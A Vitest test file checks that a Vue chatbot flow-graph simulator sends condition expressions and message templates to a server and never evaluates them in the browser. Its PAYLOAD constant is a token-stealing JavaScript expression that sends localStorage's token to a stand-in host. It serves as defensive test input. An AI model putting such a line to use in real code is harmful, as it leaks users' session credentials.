import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest'
import { ref } from 'vue'

// The simulator must ask the server, never evaluate author text itself
// (review SEC-21 / DUP-15).
const post = vi.fn()
vi.mock('@/services/api', () => ({ api: { post: (...args: any[]) => post(...args) } }))

import { useFlowGraphSimulation, PREVIEW_EVALUATE_PATH } from './useFlowGraphSimulation'

const PAYLOAD = "fetch('//x?'+localStorage.getItem('token'))||true"

function conditionGraph(expression: string): any {
  return {
    version: 2,
    entry_node: 'cond',
    nodes: [
      { id: 'cond', type: 'condition', label: 'cond', config: { expression } },
      { id: 'yes', type: 'end', label: 'yes', config: { message: 'YES' } },
      { id: 'no', type: 'end', label: 'no', config: { message: 'NO {{name}}' } },
    ],
    edges: [
      { from: 'cond', to: 'yes', condition: 'true' },
      { from: 'cond', to: 'no', condition: 'false' },
    ],
  }
}

function answer(fn: (item: any) => any) {
  post.mockImplementation(async (_path: string, body: any) => ({
    data: { data: { timezone: 'Asia/Karachi', results: body.items.map((i: any) => ({ id: i.id, ...fn(i) })) } },
  }))
}

describe('useFlowGraphSimulation', () => {
  let FunctionSpy: any
  const RealFunction = globalThis.Function

  beforeEach(() => {
    post.mockReset()
    // Any attempt to build a function from a string would go through the
    // Function constructor; replace it with a spy that records and refuses.
    FunctionSpy = vi.fn(() => {
      throw new Error('Function constructor must not be used')
    })
    ;(globalThis as any).Function = FunctionSpy
  })

  afterEach(() => {
    ;(globalThis as any).Function = RealFunction
  })

  it('sends conditions to the server and follows the edge it returns', async () => {
    answer((item) =>
      item.kind === 'condition'
        ? { ok: true, outcome: 'false' }
        : { ok: true, text: 'NO Alice' },
    )
    const sim = useFlowGraphSimulation(ref(conditionGraph(PAYLOAD)), ref({}))
    await sim.startSimulation()

    expect(FunctionSpy).not.toHaveBeenCalled()
    expect(post).toHaveBeenCalled()
    const [path, body] = post.mock.calls[0]
    expect(path).toBe(PREVIEW_EVALUATE_PATH)
    expect(body.items).toEqual([{ id: 'item', kind: 'condition', expression: PAYLOAD }])
    expect(body.variables).toMatchObject({ phone_number: expect.any(String) })

    // Message text went through the server's template engine too.
    const templateCall = post.mock.calls.find(([, b]) => b.items[0].kind === 'template')
    expect(templateCall?.[1].items[0].template).toBe('NO {{name}}')
    expect(sim.state.messages.some((m) => m.type === 'bot' && m.content === 'NO Alice')).toBe(true)
  })

  it('sends the sample contact id when one is set', async () => {
    answer(() => ({ ok: true, outcome: 'true' }))
    const sim = useFlowGraphSimulation(ref(conditionGraph('contact.name == "x"')), ref({}))
    sim.previewContactId.value = '11111111-1111-1111-1111-111111111111'
    await sim.startSimulation()
    expect(post.mock.calls[0][1].contact_id).toBe('11111111-1111-1111-1111-111111111111')
    expect(sim.state.messages.some((m) => m.content === 'YES')).toBe(true)
  })

  it('reports an expression the server could not evaluate, and takes the runtime edge', async () => {
    answer((item) =>
      item.kind === 'condition'
        ? { ok: false, outcome: 'false', error: 'compile: unexpected token' }
        : { ok: true, text: 'NO' },
    )
    const sim = useFlowGraphSimulation(ref(conditionGraph('a ==')), ref({}))
    await sim.startSimulation()
    expect(sim.state.messages.some((m) => m.type === 'system' && m.content.includes("couldn't evaluate"))).toBe(true)
    expect(sim.state.messages.some((m) => m.content === 'NO')).toBe(true)
  })

  it('pauses with a clear message, rather than a silent false, when the server is unreachable', async () => {
    post.mockRejectedValue(new Error('Network Error'))
    const sim = useFlowGraphSimulation(ref(conditionGraph('true')), ref({}))
    await sim.startSimulation()

    expect(sim.state.status).toBe('paused')
    expect(sim.state.currentStepName).toBe('cond')
    expect(sim.state.messages.some((m) => m.type === 'system' && m.content.includes("Couldn't evaluate this condition"))).toBe(true)
    expect(sim.state.messages.some((m) => m.content === 'NO' || m.content === 'YES')).toBe(false)
    expect(FunctionSpy).not.toHaveBeenCalled()
  })

  it('asks the server for business hours', async () => {
    answer(() => ({ ok: true, outcome: 'in_hours' }))
    const graph = {
      version: 2,
      entry_node: 't',
      nodes: [{ id: 't', type: 'timing', label: 't', config: { schedule: [{ day: 'monday', enabled: true }] } }],
      edges: [],
    }
    const sim = useFlowGraphSimulation(ref(graph as any), ref({}))
    await sim.startSimulation()
    expect(post.mock.calls[0][1].items[0]).toMatchObject({ kind: 'timing', schedule: [{ day: 'monday', enabled: true }] })
    expect(sim.orgTimezone.value).toBe('Asia/Karachi')
  })
})
